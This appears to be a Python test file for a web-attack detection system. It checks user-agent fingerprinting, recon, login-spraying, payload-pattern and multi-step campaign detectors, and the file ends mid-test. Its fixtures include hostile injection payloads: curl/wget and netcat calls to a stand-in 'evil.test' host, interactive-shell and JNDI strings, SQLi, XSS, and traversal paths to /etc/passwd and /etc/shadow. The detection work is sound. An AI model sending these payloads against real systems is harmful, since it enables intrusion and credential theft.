"""Tests for every detector including campaign positive & negative controls."""

from __future__ import annotations

import unittest

from adf_sentinel.config import default_config
from adf_sentinel.detectors.auth import AuthDetector
from adf_sentinel.detectors.campaign import CampaignDetector, pause_dispersion
from adf_sentinel.detectors.fingerprint import FingerprintDetector, UATable
from adf_sentinel.detectors.health import HealthDetector
from adf_sentinel.detectors.patterns import PatternsDetector, match_patterns
from adf_sentinel.detectors.recon import ReconDetector
from adf_sentinel.detectors.signature import SignatureDetector
from adf_sentinel.model import AlertEvent, Event, LivenessEvent


def _ev(ts: float, path: str = "/", status: int = 200, ua: str = "Mozilla/5.0 Chrome/120.0",
        method: str = "GET", src: str = "198.51.100.5", user: str = "", location: str = "",
        query: str = "", nbytes: int = 512, body: str = "",
        headers: dict[str, str] | None = None) -> Event:
    return Event(
        ts=ts, asset="app", src=src, method=method, path=path, query=query, status=status,
        ua=ua, bytes=nbytes, user=user, location=location, entity=src,
        body=body, headers=dict(headers) if headers else {},
    )


class TestFingerprintDetector(unittest.TestCase):
    def test_offensive_scripted_monitor_and_once_only(self) -> None:
        cfg = default_config()
        ua = UATable()
        det = FingerprintDetector(cfg, ua)

        # Offensive -> low, emitted once.
        f1 = det.observe(_ev(10.0, ua="sqlmap/1.8.2#stable"))
        self.assertEqual(len(f1), 1)
        self.assertEqual(f1[0].severity, "low")
        self.assertEqual(f1[0].basis, "measured")
        self.assertIn("sqlmap", f1[0].title.lower())
        self.assertEqual(det.observe(_ev(11.0, ua="sqlmap/1.8.2#stable")), [])

        # Scripted -> info.
        f2 = det.observe(_ev(12.0, ua="curl/8.4.0"))
        self.assertEqual(len(f2), 1)
        self.assertEqual(f2[0].severity, "info")

        # Empty UA -> scripted / info.
        f3 = det.observe(_ev(13.0, ua=""))
        self.assertEqual(len(f3), 1)
        self.assertEqual(f3[0].severity, "info")
        self.assertEqual(f3[0].features["tool"], "empty-ua")

        # Monitor -> info.
        f4 = det.observe(_ev(14.0, ua="UptimeRobot/2.0"))
        self.assertEqual(len(f4), 1)
        self.assertEqual(f4[0].severity, "info")

        # Regular browser -> no finding.
        self.assertEqual(det.observe(_ev(15.0, ua="Mozilla/5.0 (X11; Linux x86_64) Chrome/125.0")), [])


class TestReconDetector(unittest.TestCase):
    def test_below_threshold_vs_fires(self) -> None:
        cfg = default_config()
        det = ReconDetector(cfg, UATable())

        # 59 requests to 59 paths -> below recon_min_requests (60).
        for i in range(59):
            self.assertEqual(det.observe(_ev(100.0 + i * 0.5, path=f"/p/{i}", status=404)), [])

        # 60th request -> fires medium with required features.
        got = det.observe(_ev(130.0, path="/p/59", status=404))
        self.assertEqual(len(got), 1)
        f = got[0]
        self.assertEqual(f.category, "recon")
        self.assertEqual(f.severity, "medium")
        self.assertEqual(f.basis, "measured")
        for key in ("requests", "distinct_paths", "window_s", "path_entropy_bits", "median_gap_s"):
            self.assertIn(key, f.features)
        self.assertEqual(f.features["requests"], 60)
        self.assertEqual(f.features["distinct_paths"], 60)

    def test_many_requests_to_few_paths_does_not_fire(self) -> None:
        cfg = default_config()
        det = ReconDetector(cfg, UATable())
        for i in range(100):
            self.assertEqual(det.observe(_ev(100.0 + i * 0.2, path=f"/static/{i % 5}")), [])


class TestAuthDetector(unittest.TestCase):
    def test_guessing_spray_redirect_and_success_after_failures(self) -> None:
        cfg = default_config()
        det = AuthDetector(cfg, UATable())

        # 4 failures (below auth_min_usernames=5 and auth_success_after_failures=5) -> nothing.
        for i in range(4):
            self.assertEqual(det.observe(_ev(100.0 + i, path="/login", method="POST", status=401, user=f"u{i}")), [])

        # 5th failure via 302 redirect back to /login -> triggers auth-spray!
        f_spray = det.observe(_ev(105.0, path="/login", method="POST", status=302, location="/login?err=1", user="u4"))
        self.assertTrue(any(f.category == "auth-spray" and f.severity == "medium" for f in f_spray))

        # GET /login 200 (loading login page) must NOT trigger auth-success-after-failures.
        self.assertEqual(det.observe(_ev(106.0, path="/login", method="GET", status=200)), [])

        # 5 more failures (total 10) -> triggers auth-guessing!
        got_guess = []
        for i in range(5):
            got_guess.extend(det.observe(_ev(110.0 + i, path="/login", method="POST", status=403, user="u0")))
        self.assertTrue(any(f.category == "auth-guessing" and f.severity == "medium" for f in got_guess))

        # POST /login 200 -> triggers auth-success-after-failures (high)!
        got_ok = det.observe(_ev(120.0, path="/login", method="POST", status=200, user="u2"))
        self.assertEqual(len(got_ok), 1)
        self.assertEqual(got_ok[0].category, "auth-success-after-failures")
        self.assertEqual(got_ok[0].severity, "high")


class TestSignatureDetector(unittest.TestCase):
    def test_signature_categories_and_sid(self) -> None:
        det = SignatureDetector(default_config(), UATable())
        a1 = AlertEvent(ts=100.0, asset="app", src="1.2.3.4", entity="1.2.3.4",
                        signature="SQLi probe", signature_id=9100001, category="attack-attempt", severity="medium")
        f1 = det.observe(a1)
        self.assertEqual(len(f1), 1)
        self.assertEqual(f1[0].category, "attack-attempt")
        self.assertEqual(f1[0].severity, "medium")
        self.assertEqual(f1[0].detections[0]["signature_id"], 9100001)

        a2 = AlertEvent(ts=101.0, asset="app", src="1.2.3.4", entity="1.2.3.4",
                        signature="RCE output", signature_id=9100003, category="exploit-success", severity="critical")
        f2 = det.observe(a2)
        self.assertEqual(f2[0].category, "exploit-success")
        self.assertEqual(f2[0].severity, "critical")


class TestPatternsDetector(unittest.TestCase):
    def test_pattern_table_positives_and_negatives(self) -> None:
        positives = [
            # traversal
            ("/files/../../secret", "", "traversal"),
            ("/%2e%2e", "", "traversal"),
            ("/files/..%2fsecret", "", "traversal"),
            ("/files/%2e%2e%2fsecret", "", "traversal"),
            ("/files/%252e%252e%252fsecret", "", "traversal"),
            # sensitive-file
            ("/etc/passwd", "", "sensitive-file"),
            ("/etc/shadow", "", "sensitive-file"),
            ("/.env", "", "sensitive-file"),
            ("/.git/config", "", "sensitive-file"),
            ("/proc/self/environ", "", "sensitive-file"),
            ("/windows/win.ini", "", "sensitive-file"),
            # null-byte (single & double-encoded)
            ("/download", "f=shell.php%00.png", "null-byte"),
            ("/download", "f=shell.php%2500.png", "null-byte"),
            # sqli
            ("/search", "q=union+select+1,2", "sqli"),
            ("/search", "q=union/**/select+1,2", "sqli"),
            ("/login", "u='+or+'1'='1", "sqli"),
            ("/login", "u='+or+1=1", "sqli"),
            ("/api", "id=1+and+sleep(5)", "sqli"),
            ("/api", "id=benchmark(100000,md5(1))", "sqli"),
            ("/api", "id=1;waitfor+delay+'0:0:5'", "sqli"),
            # cmd-injection
            ("/ping", "host=127.0.0.1;id", "cmd-injection"),
            ("/ping", "host=127.0.0.1|whoami", "cmd-injection"),
            ("/ping", "host=127.0.0.1||uname+-a", "cmd-injection"),
            ("/ping", "host=127.0.0.1&&cat+/etc/hosts", "cmd-injection"),
            ("/ping", "host=$(curl+http://evil.test)", "cmd-injection"),
            ("/ping", "host=`wget+http://evil.test`", "cmd-injection"),
            ("/ping", "host=a;ls+-la", "cmd-injection"),
            ("/ping", "host=a;ping+-c+1+127.0.0.1", "cmd-injection"),
            ("/ping", "host=a;nc+1.2.3.4+4444", "cmd-injection"),
            ("/ping", "host=a;bash+-i", "cmd-injection"),
            ("/ping", "host=a;sh+-c+id", "cmd-injection"),
            # xss
            ("/search", "q=<script>alert(1)</script>", "xss"),
            ("/search", "q=<img+src=x+onerror=alert(1)>", "xss"),
            ("/go", "next=javascript:alert(1)", "xss"),
            # ssti-jndi
            ("/render", "tpl={{7*7}}", "ssti-jndi"),
            ("/api", "h=${jndi:ldap://evil.test/a}", "ssti-jndi"),
        ]
        for path, query, expected_cls in positives:
            classes = {c for c, _ in match_patterns(path, query)}
            self.assertIn(expected_cls, classes, f"expected {expected_cls} for {path}?{query}")

        negatives = [
            ("/api/challenges/abc-123", ""),
            ("/search", "q=union+of+states"),
            ("/search", "q=hello"),
            ("/login", ""),
            ("/items;id=42", ""),
            ("/docs/my.envelope", ""),
            ("/compare/v1.0..v2.0", ""),
            ("/docs/javascript/intro", ""),
        ]
        for path, query in negatives:
            self.assertEqual(match_patterns(path, query), [], f"unexpected hit on {path}?{query}")

    def test_detector_finding_schema_multiclass_cooldown_and_redaction(self) -> None:
        det = PatternsDetector(default_config(), UATable())

        # Non-Event inputs are ignored.
        self.assertEqual(det.observe(LivenessEvent(ts=10.0)), [])
        self.assertEqual(det.observe(AlertEvent(
            ts=11.0, asset="app", src="1.2.3.4", entity="1.2.3.4",
            signature="x", signature_id=1, path="/.env",
        )), [])

        # Single event matching two classes (traversal + sensitive-file) with double-encoding & secret.
        ev1 = _ev(100.0, path="/dl", query="token=TopSecret123&file=%252e%252e%252fetc%252fpasswd")
        got1 = det.observe(ev1)
        self.assertEqual(len(got1), 2)
        by_cls = {f.features["class"]: f for f in got1}
        self.assertEqual(set(by_cls), {"traversal", "sensitive-file"})
        for cls, f in by_cls.items():
            self.assertEqual(f.category, "attack-attempt")
            self.assertEqual(f.severity, "medium")
            self.assertEqual(f.basis, "measured")
            self.assertEqual(f.key, f"pattern|app|198.51.100.5|{cls}")
            self.assertEqual(f.detections[0]["rule"], f"adfs:pattern:{cls}")
            self.assertEqual(f.detections[0]["count"], 1)
            # Raw percent-encoded excerpt preserved in evidence, secret redacted.
            self.assertIn("%252e%252e", f.evidence[0]["path"])
            self.assertNotIn("TopSecret123", f.evidence[0]["path"])
            self.assertNotIn("TopSecret123", f.features["path"])

        # Same class within 30s -> suppressed by cooldown; different class -> emitted.
        self.assertEqual(det.observe(_ev(110.0, path="/.env")), [])
        got_cmd = det.observe(_ev(115.0, path="/ping", query="host=127.0.0.1;id"))
        self.assertEqual(len(got_cmd), 1)
        self.assertEqual(got_cmd[0].features["class"], "cmd-injection")

        # After 30s -> re-emits.
        got_again = det.observe(_ev(131.0, path="/.env"))
        self.assertEqual(len(got_again), 1)
        self.assertEqual(got_again[0].features["class"], "sensitive-file")

        # Snapshot / restore / prune round-trip.
        snap = det.snapshot()
        det2 = PatternsDetector(default_config(), UATable())
        det2.restore(snap)
        self.assertEqual(det2.observe(_ev(140.0, path="/.env")), [])
        det2.prune(200.0)
        self.assertEqual(len(det2.observe(_ev(201.0, path="/.env"))), 1)

    def test_body_pattern_matching_double_encoding_and_source_features(self) -> None:
        # Pure helper: SQLi and cmd-injection only in body match; benign body does not.
        self.assertEqual(match_patterns("/api/echo", "", "hello"), [])
        self.assertEqual(match_patterns("/api/login", "", '{"username":"alice","password":"Winter2026!"}'), [])
        sqli_hits = {c for c, _ in match_patterns("/api/search", "", '{"q": "1 UNION SELECT 1,2"}')}
        self.assertIn("sqli", sqli_hits)
        cmd_hits = {c for c, _ in match_patterns("/api/ping", "", "host=127.0.0.1;whoami")}
        self.assertIn("cmd-injection", cmd_hits)
        # Double-encoded payloads in the body match (up to 2 passes).
        dbl_sqli = {c for c, _ in match_patterns("/api/search", "", "q=1%2527%2520or%2520%25271%2527%253D%25271")}
        self.assertIn("sqli", dbl_sqli)
        dbl_cmd = {c for c, _ in match_patterns("/api/ping", "", "host=127.0.0.1%253Bid")}
        self.assertIn("cmd-injection", dbl_cmd)

        # Detector: body-only hit sets source="body" and body_match=True; raw body is not leaked.
        det = PatternsDetector(default_config(), UATable())
        ev_body = _ev(
            100.0, path="/api/ping", method="POST",
            body="secret=TopSecretBodyVal&host=127.0.0.1;id",
        )
        got_body = det.observe(ev_body)
        self.assertEqual(len(got_body), 1)
        fb = got_body[0]
        self.assertEqual(fb.features["class"], "cmd-injection")
        self.assertEqual(fb.features["source"], "body")
        self.assertTrue(fb.features["body_match"])
        self.assertNotIn("body", fb.features)
        self.assertEqual(fb.features["path"], "/api/ping")
        self.assertEqual(fb.evidence[0]["path"], "/api/ping")
        self.assertNotIn("TopSecretBodyVal", str(fb.evidence))

        # Benign body emits nothing.
        self.assertEqual(det.observe(_ev(101.0, path="/api/echo", method="POST", body="hello")), [])

        # Path hit and query hit keep source="path" / "query" and do not set body_match.
        got_path = det.observe(_ev(102.0, path="/.env"))
        self.assertEqual(len(got_path), 1)
        self.assertEqual(got_path[0].features["source"], "path")
        self.assertNotIn("body_match", got_path[0].features)

        got_query = det.observe(_ev(103.0, path="/search", query="q=union+select+1,2"))
        self.assertEqual(len(got_query), 1)
        self.assertEqual(got_query[0].features["source"], "query")
        self.assertNotIn("body_match", got_query[0].features)


class TestCampaignDetector(unittest.TestCase):
    def _run(self, events: list[Event | AlertEvent], **detect_overrides: object) -> list:
        cfg = default_config(detect=detect_overrides) if detect_overrides else default_config()
        ua = UATable()
        det = CampaignDetector(cfg, ua)
        out = []
        for ev in events:
            if isinstance(ev, Event):
                ev.tool, ev.tool_class = ua.classify(ev.ua)
            out.extend(det.observe(ev))
        return out

    def test_multi_tool_agent_fires_high_and_escalates_on_exploit_success(self) -> None:
        evs: list[Event | AlertEvent] = [
            # Episode 1: curl recon
            _ev(100.0, "/robots.txt", ua="curl/8.4.0"),
            _ev(100.5, "/sitemap.xml", ua="curl/8.4.0"),
            # 15s think pause -> Episode 2: ffuf enumeration (9x 404 + 1x 200 revealed -> enum stage)
            _ev(115.5, "/admin/0", status=200, ua="Fuzz Faster U Fool v2.1"),
            *[_ev(115.5 + i * 0.3, f"/admin/{i}", status=404, ua="Fuzz Faster U Fool v2.1") for i in range(1, 10)],
            # 27.3s think pause -> Episode 3: nuclei pivots onto revealed /admin/0 (probe + adaptation) -> fires high!
            _ev(145.5, "/admin/0/.env", status=403, ua="Nuclei - Open-source project"),
            # 13s think pause -> Episode 4: exploit-success (impact stage) -> escalates to critical!
            AlertEvent(ts=158.5, asset="app", src="198.51.100.5", entity="198.51.100.5",
                       signature="RCE output", signature_id=9100003,
                       category="exploit-success", severity="critical"),
        ]
        findings = self._run(evs)
        self.assertGreaterEqual(len(findings), 2)
        self.assertEqual(findings[0].category, "campaign")
        self.assertEqual(findings[0].basis, "inferred")
        self.assertEqual(findings[0].severity, "high")
        self.assertEqual(findings[0].features["variant"], "multi-tool")
        self.assertEqual(findings[0].features["stages"], ["enum", "probe:sensitive-file"])
        self.assertIn("stages: enum, probe:sensitive-file", findings[0].title)
        self.assertGreaterEqual(findings[0].features["confidence"], 0.65)
        self.assertLessEqual(findings[0].features["confidence"], 1.0)
        self.assertEqual(findings[0].features["adaptation"], 0.33)
        self.assertEqual(findings[0].features["adaptation_hits"], 1)
        self.assertEqual(
            set(findings[0].features["confidence_parts"]),
            {
                "episodes", "attack_episodes", "tool_diversity", "think_time_pauses",
                "exploit_success", "stages", "adaptation",
            },
        )
        self.assertEqual(findings[-1].severity, "critical")
        self.assertTrue(findings[-1].features["exploit_success"])
        self.assertEqual(findings[-1].features["stages"], ["enum", "impact", "probe:sensitive-file"])

    def test_single_tool_slow_agent_fires_medium(self) -> None:
        evs = []
        t = 100.0
        # Ep 0: 10 distinct paths -> enum stage
        for j in range(10):
            evs.append(_ev(t + j * 0.4, f"/probe/0/{j}", status=404, ua="Fuzz Faster U Fool v2.1"))
        t += 18.0
        # Ep 1..2: further probes with realistic irregular LLM pauses
        for ep, step in ((1, 28.0), (2, 16.0)):
            for j in range(3):
                evs.append(_ev(t + j * 0.4, f"/probe/{ep}/{j}", status=404, ua="Fuzz Faster U Fool v2.1"))
            t += step
        # Ep 3..4: auth failures -> auth stage
        for step in (32.0, 20.0):
            for j in range(3):
                evs.append(_ev(t + j * 0.4, "/login", method="POST", status=401, ua="Fuzz Faster U Fool v2.1"))
            t += step
        findings = self._run(evs)
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, "medium")
        self.assertEqual(findings[0].features["variant"], "single-tool")
        self.assertEqual(findings[0].features["stages"], ["auth", "enum"])

    def test_adaptive_gap_shrinks_for_fast_scanner(self) -> None:
        evs = []
        # 3 fast bursts (>=20 requests total, 0.05s intra-burst gap) separated by 5.5s pauses (<8s default, >4s min).
        t = 100.0
        for j in range(6):
            evs.append(_ev(t + j * 0.05, f"/f/0/{j}", ua="curl/8.4.0"))
        t += 5.5
        for j in range(10):  # 10 distinct paths, 90% 404 + /f/1/0 revealed (200) -> enum stage
            evs.append(_ev(t + j * 0.05, f"/f/1/{j}", status=200 if j == 0 else 404, ua="Fuzz Faster U Fool v2.1"))
        t += 6.0  # 5.5s pause after ep 1 ends at t-0.5
        for j in range(6):
            path = "/f/1/0/.env" if j == 0 else f"/f/2/{j}"  # probe stage + prefix adaptation on /f/1/0
            evs.append(_ev(t + j * 0.05, path, status=404, ua="Nuclei/3.1"))
        findings = self._run(evs)
        self.assertTrue(any(f.category == "campaign" and f.severity == "high" for f in findings))
        self.assertLess(findings[0].features["episode_gap_s"], 8.0)

    def test_empty_ua_excluded_from_tools(self) -> None:
        # One offensive tool (ffuf) + empty-UA client across 3 episodes and 2 stages:
        # empty-ua must NOT count as a second tool, so multi-tool (needs >=2 tools) must NOT fire,
        # and single-tool needs >=5 episodes, so 3 episodes produces no campaign.
        evs = [
            # Ep 1: empty-ua probing /.env (probe stage, attack signal)
            _ev(100.0, "/.env", status=404, ua=""),
            _ev(100.5, "/.git/config", status=404, ua="-"),
            # Ep 2: ffuf enumerating 10 paths (enum stage, attack signal)
            *[_ev(120.0 + i * 0.3, f"/dir/{i}", status=404, ua="Fuzz Faster U Fool v2.1") for i in range(10)],
            # Ep 3: empty-ua failed auth (auth stage, attack signal)
            _ev(145.0, "/login", method="POST", status=401, ua=""),
            _ev(145.5, "/login", method="POST", status=401, ua=""),
        ]
        cfg = default_config()
        ua = UATable()
        det = CampaignDetector(cfg, ua)
        findings = []
        for ev in evs:
            ev.tool, ev.tool_class = ua.classify(ev.ua)
            findings.extend(det.observe(ev))
        self.assertEqual(findings, [])
        st = det.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st)
        feat = det.analyse(list(st.events))
        self.assertEqual(feat["tools"], ["ffuf"])
        self.assertNotIn("empty-ua", feat["tools"])

    def test_curl_only_agent_pattern_and_auth_signals_fire_single_tool(self) -> None:
        # Access-log-only curl agent with no offensive UA and no Suricata alerts.
        evs: list[Event | AlertEvent] = []
        t = 100.0
        # Ep 1: 10 missing paths (404-heavy sweep -> enum)
        for i in range(10):
            evs.append(_ev(t + i * 0.2, f"/p/{i}", status=404, ua="curl/8.5.0"))
        t += 14.0
        # Ep 2: cmd injection (probe, attack ep 1)
        evs.append(_ev(t, "/ping", query="host=127.0.0.1;id", status=400, ua="curl/8.5.0"))
        t += 26.0
        # Ep 3: traversal + sensitive file (probe, attack ep 2)
        evs.append(_ev(t, "/dl", query="file=../../../../etc/passwd", status=403, ua="curl/8.5.0"))
        t += 11.0
        # Ep 4: failed auth via 302 redirect back to /login (auth, attack ep 3)
        evs.append(_ev(t, "/login", method="POST", status=302, location="/login?err=1", ua="curl/8.5.0"))
        t += 22.0
        # Ep 5: failed auth 401 (auth, attack ep 4)
        evs.append(_ev(t, "/api/auth/login", method="POST", status=401, ua="curl/8.5.0"))

        findings = self._run(evs)
        self.assertEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f.category, "campaign")
        self.assertEqual(f.severity, "medium")
        self.assertEqual(f.features["variant"], "single-tool")
        self.assertEqual(f.features["tools"], ["curl"])
        self.assertEqual(
            f.features["stages"],
            ["auth", "enum", "probe:cmd-injection", "probe:sensitive-file", "probe:traversal"],
        )

    def test_per_class_probe_stages_and_signature_stage(self) -> None:
        cfg = default_config()
        ua = UATable()

        # Two different URI pattern classes -> 2 distinct probe:<class> stages.
        det1 = CampaignDetector(cfg, ua)
        det1.observe(_ev(100.0, "/search", query="q=union+select+1,2", ua="curl/8.5.0"))
        det1.observe(_ev(101.0, "/search", query="q=<script>alert(1)</script>", ua="curl/8.5.0"))
        st1 = det1.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st1)
        self.assertEqual(det1.analyse(list(st1.events))["stages"], ["probe:sqli", "probe:xss"])

        # Same class repeated across different paths -> still 1 stage.
        det2 = CampaignDetector(cfg, ua)
        det2.observe(_ev(100.0, "/.env", status=404, ua="curl/8.5.0"))
        det2.observe(_ev(101.0, "/.git/config", status=404, ua="curl/8.5.0"))
        det2.observe(_ev(102.0, "/etc/passwd", status=404, ua="curl/8.5.0"))
        st2 = det2.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st2)
        self.assertEqual(det2.analyse(list(st2.events))["stages"], ["probe:sensitive-file"])

        # Suricata attack-attempt / vuln-confirmed alert -> probe:signature (distinct from URI classes).
        det3 = CampaignDetector(cfg, ua)
        det3.observe(_ev(100.0, "/.env", status=404, ua="curl/8.5.0"))
        det3.observe(AlertEvent(
            ts=120.0, asset="app", src="198.51.100.5", entity="198.51.100.5",
            signature="DB error disclosure", signature_id=9100004,
            category="vuln-confirmed", severity="high",
        ))
        st3 = det3.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st3)
        self.assertEqual(det3.analyse(list(st3.events))["stages"], ["probe:sensitive-file", "probe:signature"])

    def test_curl_only_multi_class_probes_fires_single_tool_campaign(self) -> None:
        # Mirrors the real lab run: 17 curl-only events over ~6 minutes with benign fetches,
        # traversal+sensitive-file download probes, and cmd-injection ping probes (no enum/auth).
        evs: list[Event | AlertEvent] = [
            # Ep 1 (t=0..1s): initial page reads
            _ev(0.0, "/", ua="curl/8.5.0"),
            _ev(0.5, "/robots.txt", ua="curl/8.5.0"),
            _ev(1.0, "/vuln/download", ua="curl/8.5.0"),
            # Ep 2 (t=32..32.5s): traversal + sensitive-file
            _ev(32.0, "/vuln/download", query="file=../../../../etc/passwd", status=200, ua="curl/8.5.0"),
            _ev(32.5, "/vuln/download", query="file=../../../../etc/shadow", status=403, ua="curl/8.5.0"),
            # Ep 3 (t=92..92.5s): benign recon of ping endpoint
            _ev(92.0, "/vuln/ping", query="host=127.0.0.1", status=200, ua="curl/8.5.0"),
            _ev(92.5, "/about", status=200, ua="curl/8.5.0"),
            # Ep 4 (t=130..131s): cmd-injection
            _ev(130.0, "/vuln/ping", query="host=127.0.0.1;id", status=200, ua="curl/8.5.0"),
            _ev(130.5, "/vuln/ping", query="host=127.0.0.1;whoami", status=200, ua="curl/8.5.0"),
            _ev(131.0, "/vuln/ping", query="host=127.0.0.1|uname+-a", status=200, ua="curl/8.5.0"),
            # Ep 5 (t=185..185.5s): further traversal + sensitive-file reads
            _ev(185.0, "/vuln/download", query="file=../../../../proc/self/environ", status=200, ua="curl/8.5.0"),
            _ev(185.5, "/vuln/download", query="file=../../.env", status=200, ua="curl/8.5.0"),
            # Ep 6 (t=250..250.5s): benign check + cmd-injection
            _ev(250.0, "/status", status=200, ua="curl/8.5.0"),
            _ev(250.5, "/vuln/ping", query="host=127.0.0.1&&cat+/etc/passwd", status=200, ua="curl/8.5.0"),
            # Ep 7 (t=290..291s): follow-up reads
            _ev(290.0, "/", status=200, ua="curl/8.5.0"),
            _ev(290.5, "/vuln/ping", query="host=$(id)", status=200, ua="curl/8.5.0"),
            _ev(291.0, "/vuln/download", query="file=../../../etc/passwd", status=200, ua="curl/8.5.0"),
        ]
        self.assertEqual(len(evs), 17)
        findings = self._run(evs)
        self.assertGreaterEqual(len(findings), 1)
        f = findings[0]
        self.assertEqual(f.category, "campaign")
        self.assertEqual(f.severity, "medium")
        self.assertEqual(f.features["variant"], "single-tool")
        self.assertEqual(f.features["tools"], ["curl"])
        self.assertEqual(
            f.features["stages"],
            ["probe:cmd-injection", "probe:sensitive-file", "probe:traversal"],
        )

    def test_negative_control_sensitive_file_only_does_not_fire_campaign(self) -> None:
        # Case A: one-shot drive-by probing /.env, /.git/config, /etc/passwd.
        driveby = [
            _ev(100.0, "/.env", status=404, ua="curl/8.5.0"),
            _ev(100.8, "/.git/config", status=404, ua="curl/8.5.0"),
            _ev(101.6, "/etc/passwd", status=404, ua="curl/8.5.0"),
        ]
        self.assertEqual(self._run(driveby), [])

        # Case B: even across 5 episodes with LLM-like 20s pauses, hitting only sensitive-file
        # patterns yields a single stage (probe:sensitive-file) and must NOT fire.
        paths = ["/.env", "/.git/config", "/etc/passwd", "/etc/shadow", "/windows/win.ini"]
        repeated = [_ev(100.0 + i * 20.0, p, status=404, ua="curl/8.5.0") for i, p in enumerate(paths)]
        self.assertEqual(self._run(repeated), [])

    def test_auth_stage_requires_real_auth_interaction(self) -> None:
        cfg = default_config()
        ua = UATable()

        # Plain GET / HEAD to /login with 200 or 404 must NOT add the "auth" stage or an attack signal.
        det_get = CampaignDetector(cfg, ua)
        for idx, (method, status) in enumerate((("GET", 200), ("GET", 404), ("HEAD", 200))):
            det_get.observe(_ev(100.0 + idx, "/login", method=method, status=status, ua="curl/8.5.0"))
        st_get = det_get.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st_get)
        feat_get = det_get.analyse(list(st_get.events))
        self.assertEqual(feat_get["stages"], [])
        self.assertEqual(feat_get["attack_episodes"], 0)

        # POST /login 401 -> adds "auth" stage AND counts as an attack episode.
        det_fail = CampaignDetector(cfg, ua)
        det_fail.observe(_ev(100.0, "/login", method="POST", status=401, ua="curl/8.5.0"))
        st_fail = det_fail.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st_fail)
        feat_fail = det_fail.analyse(list(st_fail.events))
        self.assertEqual(feat_fail["stages"], ["auth"])
        self.assertEqual(feat_fail["attack_episodes"], 1)

        # POST /login 200 -> adds "auth" stage (credential submission / login success).
        det_ok = CampaignDetector(cfg, ua)
        det_ok.observe(_ev(100.0, "/login", method="POST", status=200, ua="curl/8.5.0"))
        st_ok = det_ok.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st_ok)
        self.assertEqual(det_ok.analyse(list(st_ok.events))["stages"], ["auth"])

        # Wordlist sweep hitting GET /login 200 alongside enum paths must stay single-stage ("enum")
        # and MUST NOT satisfy the 2-stage gate.
        sweep = []
        t = 100.0
        for ep, ua_str in enumerate(("Nmap Scripting Engine", "Fuzz Faster U Fool v2.1", "Nikto/2.1.6")):
            sweep.append(_ev(t, "/login", method="GET", status=200, ua=ua_str))
            for j in range(11):
                sweep.append(_ev(t + (j + 1) * 0.3, f"/wordlist/{ep}/{j}", status=404, ua=ua_str))
            t += 24.0
        self.assertEqual(self._run(sweep), [])

    def test_negative_control_single_stage_dast_pipeline_blocked_by_stage_gate(self) -> None:
        # 3 offensive tools, 3 episodes, 20s pauses (confidence 0.80), but enumeration only (1 stage).
        evs = []
        t = 100.0
        for ep, ua_str in enumerate(("Nmap Scripting Engine", "Fuzz Faster U Fool v2.1", "Nikto/2.1.6")):
            for j in range(12):
                evs.append(_ev(t + j * 0.3, f"/scan/{ep}/{j}", status=404, ua=ua_str))
            t += 24.0
        self.assertEqual(self._run(evs), [])

    def test_negative_control_two_tool_human_pentester_long_pauses(self) -> None:
        # 2 offensive tools, 3 episodes, 2 stages (enum + auth), but 4-minute human pauses (think_time = 0).
        evs = [
            *[_ev(100.0 + i * 0.3, f"/dir/{i}", status=404, ua="Fuzz Faster U Fool v2.1") for i in range(12)],
            *[_ev(350.0 + i * 0.3, f"/nikto/{i}", status=404, ua="Nikto/2.1.6") for i in range(12)],
            _ev(600.0, "/login", method="POST", status=401, ua="Nikto/2.1.6"),
            _ev(601.0, "/login", method="POST", status=401, ua="Nikto/2.1.6"),
        ]
        self.assertEqual(self._run(evs), [])

    def test_negative_control_below_min_confidence(self) -> None:
        # 3 episodes, 2 attack episodes, 2 tools, 2 stages (enum, probe), think_time=1.0,
        # no adaptation -> confidence = 0.59 < 0.65.
        evs = [
            _ev(100.0, "/home", ua="curl/8.5.0"),
            *[_ev(120.0 + i * 0.3, f"/dir/{i}", status=404, ua="Fuzz Faster U Fool v2.1") for i in range(10)],
            _ev(145.0, "/.env", status=404, ua="curl/8.5.0"),
        ]
        self.assertEqual(self._run(evs), [])

    def test_campaign_snapshot_restore_and_legacy_rows(self) -> None:
        cfg = default_config()
        ua = UATable()
        det = CampaignDetector(cfg, ua)
        det.observe(_ev(100.0, "/.env", status=404, ua="curl/8.5.0"))
        snap = det.snapshot()
        det2 = CampaignDetector(cfg, ua)
        det2.restore(snap)
        st = det2.store.peek(("app", "198.51.100.5"))
        self.assertIsNotNone(st)
        self.assertEqual(det2.analyse(list(st.events))["stages"], ["probe:sensitive-file"])

        # Legacy 4-tuple (v0.1) and 6-tuple int-bitmask (early v0.2) rows restore cleanly.
        legacy = {
            "cool": {},
            "store": [
                [["app", "1.2.3.4"], 100.0, {"events": [[100.0, True, 1, "ffuf"]], "notable": []}],
                [["app", "1.2.3.5"], 100.0, {"events": [[100.0, True, 1, "curl", "/login", 3]], "notable": []}],
            ],
        }
        det2.restore(legacy)
        self.assertIsNotNone(det2.store.peek(("app", "1.2.3.4")))
        st_legacy_mask = det2.store.peek(("app", "1.2.3.5"))
        self.assertIsNotNone(st_legacy_mask)
        self.assertEqual(det2.analyse(list(st_legacy_mask.events))["stages"], ["auth", "probe:signature"])

    def test_negative_control_crawler(self) -> None:
        evs = []
        t = 100.0
        for ep in range(6):
            for j in range(10):
                evs.append(_ev(t + j * 0.5, f"/article/{ep}/{j}", ua="Googlebot/2.1 (+http://www.google.com/bot.html)"))
            t += 20.0
        self.assertEqual(self._run(evs), [])

    def test_negative_control_uptime_monitor(self) -> None:
        evs = [_ev(100.0 + i * 30.0, "/healthz", ua="UptimeRobot/2.0") for i in range(15)]
        self.assertEqual(self._run(evs), [])

    def test_negative_control_ci_multi_scripted_no_attack_signals(self) -> None:
        evs = []
        t = 100.0
        for ep, ua_str in enumerate(("curl/8.4.0", "python-requests/2.31", "go-http-client/1.1", "axios/1.7")):
            for j in range(5):
                evs.append(_ev(t + j * 0.3, f"/api/test/{ep}/{j}", ua=ua_str))
            t += 15.0
        self.assertEqual(self._run(evs), [])

    def test_negative_control_human_pentester_one_tool(self) -> None:
        # Case A: human runs sqlmap in 2 episodes (< 5).
        evs_a = [
            _ev(100.0, "/item?id=1", ua="sqlmap/1.8"),
